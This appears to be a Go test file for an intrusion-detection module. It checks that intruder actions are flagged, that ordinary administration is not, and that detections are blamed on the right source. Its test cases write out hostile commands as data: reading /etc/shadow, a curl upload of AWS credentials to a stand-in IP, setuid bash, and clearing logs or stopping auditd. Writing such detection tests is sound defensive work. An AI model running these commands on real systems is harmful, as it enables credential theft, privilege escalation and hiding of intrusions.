package detect

import (
	"slices"
	"testing"
	"time"

	"github.com/sjgmdcx/artexxetra/defensive/internal/event"
	"github.com/sjgmdcx/artexxetra/defensive/internal/store"
)

func TestWhatAnIntruderDoesIsFlagged(t *testing.T) {
	for _, c := range []struct {
		rule string
		did  event.Activity
	}{
		{secretRead, started("/bin/bash", "/bin/cat", "cat /etc/shadow")},
		{secretRead, started("/bin/sh", "/bin/tar", "tar czf /tmp/k.tgz /root/.ssh/id_ed25519")},
		{secretRead, started("/bin/sh", "/usr/bin/curl", "curl -F f=@/home/sam/.aws/credentials http://192.0.2.9")},
		{secretRead, started("/bin/sh", "/usr/bin/unshadow", "unshadow p s")},
		{newStartup, started("/bin/bash", "/usr/bin/crontab", "crontab /tmp/job")},
		{newStartup, started("/bin/bash", "/usr/bin/systemctl", "systemctl enable --now updater")},
		{newStartup, wrote("/usr/bin/tee", "/etc/systemd/system/updater.service")},
		{newStartup, wrote("/bin/cp", "/etc/cron.d/sync")},
		{newLogin, started("/bin/bash", "/usr/sbin/useradd", "useradd -m support")},
		{newLogin, wrote("/bin/bash", "/root/.ssh/authorized_keys")},
		{gainedRoot, started("/bin/bash", "/bin/chmod", "chmod u+s /tmp/bash")},
		{gainedRoot, started("/bin/bash", "/bin/chmod", "chmod 4755 /tmp/bash")},
		{gainedRoot, started("/bin/bash", "/usr/sbin/usermod", "usermod -aG sudo support")},
		{gainedRoot, started("/bin/bash", "/usr/sbin/setcap", "setcap cap_setuid+ep /usr/bin/python3")},
		{gainedRoot, wrote("/usr/bin/tee", "/etc/sudoers.d/support")},
		{coverTracks, started("/bin/bash", "/bin/sh", `sh -c "history -c; id"`)},
		{coverTracks, started("/bin/bash", "/bin/sh", `sh -c "cat /dev/null > /var/log/auth.log"`)},
		{coverTracks, started("/bin/bash", "/bin/rm", "rm -rf /var/log")},
		{coverTracks, started("/bin/bash", "/usr/bin/shred", "shred -u /root/.bash_history")},
		{coverTracks, started("/bin/bash", "/usr/bin/systemctl", "systemctl stop auditd")},
		{coverTracks, started("/bin/bash", "/sbin/auditctl", "auditctl -e 0")},
	} {
		s := newStore(t)
		got := checkEvents(t, s, did(0, c.did))
		if !slices.ContainsFunc(got, func(d store.Detection) bool { return d.Rule == c.rule }) {
			t.Errorf("%s not flagged for %+v: %+v", c.rule, c.did, got)
		}
	}
}

func TestOrdinaryAdministrationStaysQuiet(t *testing.T) {
	s := newStore(t)
	var events []event.Event
	for i, a := range []event.Activity{
		started("/bin/bash", "/bin/cat", "cat /etc/passwd /root/.ssh/id_rsa.pub"),
		started("/bin/bash", "/usr/bin/ssh", "ssh -i /root/.ssh/id_rsa db1"),
		started("/bin/bash", "/usr/bin/scp", "scp -i /root/.ssh/id_rsa app.tgz db1:/tmp"),
		started("/bin/bash", "/usr/bin/crontab", "crontab -l"),
		started("/bin/bash", "/usr/bin/systemctl", "systemctl restart nginx"),
		started("/bin/bash", "/usr/bin/systemctl", "systemctl stop shop"),
		started("/bin/bash", "/bin/chmod", "chmod 755 deploy.sh"),
		started("/bin/bash", "/bin/chmod", "chmod 1777 /srv/share"),
		started("/bin/bash", "/usr/sbin/usermod", "usermod -L sam"),
		started("/bin/bash", "/usr/sbin/usermod", "usermod -aG www-data sam"),
		started("/bin/bash", "/bin/rm", "rm -rf /tmp/build"),
		started("/bin/bash", "/bin/sh", `sh -c "echo done >> /var/log/messages"`),
		wrote("/usr/bin/dpkg", "/etc/systemd/system/nginx.service"),
		wrote("/usr/bin/ssh", "/root/.ssh/known_hosts"),
		wrote("/usr/bin/passwd", "/etc/shadow"),
	} {
		events = append(events, did(time.Duration(i)*time.Second, a))
	}
	if got := checkEvents(t, s, events...); len(got) != 0 {
		t.Fatalf("flagged: %+v", got)
	}
}

// Someone browsing the site while cron runs must not be blamed for it.
func TestAdministrationIsNotBlamedOnAVisitor(t *testing.T) {
	s := newStore(t)
	got := checkEvents(t, s,
		webAt(0, "198.51.100.7", "/basket"),
		did(time.Second, started("/usr/sbin/crond", "/bin/cat", "cat /etc/shadow")),
		webAt(time.Minute, "203.0.113.9", "/shell.php"),
		did(time.Minute+time.Second, started("/usr/sbin/php-fpm8.3", "/bin/cat", "cat /etc/shadow")))
	var sources []string
	for _, d := range got {
		if d.Rule == secretRead {
			sources = append(sources, d.Source)
		}
	}
	slices.Sort(sources)
	if !slices.Equal(sources, []string{"203.0.113.9", "machine web1"}) {
		t.Fatalf("blamed %v", sources)
	}
}
